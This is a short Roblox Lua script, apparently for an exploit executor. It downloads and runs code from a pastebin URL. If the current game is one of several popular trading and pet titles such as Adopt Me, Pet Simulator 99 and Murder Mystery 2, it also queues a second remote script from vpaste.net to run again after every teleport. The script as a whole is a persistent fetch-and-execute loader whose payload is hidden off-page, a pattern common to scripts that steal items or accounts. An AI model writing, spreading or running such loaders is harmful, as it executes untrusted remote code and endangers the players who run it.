
loadstring(game:HttpGet('https://pastebin.com/raw/Zv2S89ji'))()

if ({
    [142823291] = 'Murder Mystery 2',
    [12570841096] = 'Pets Go',
    [8737899170] = 'Pet Simulator 99',
    [12491908533] = 'Fisch',
    [920587237] = 'Adopt Me',
    [2753915549] = 'Blox Fruits',
    [15502339080] = 'Pls Donate',
})[game.PlaceId] then
    local _TeleportService = game:GetService('TeleportService')

    game:GetService('Players')
    _TeleportService:SetTeleportSetting('custom', true)
    queue_on_teleport("loadstring(game:HttpGet('http://vpaste.net/sVY0A', true))()")
end
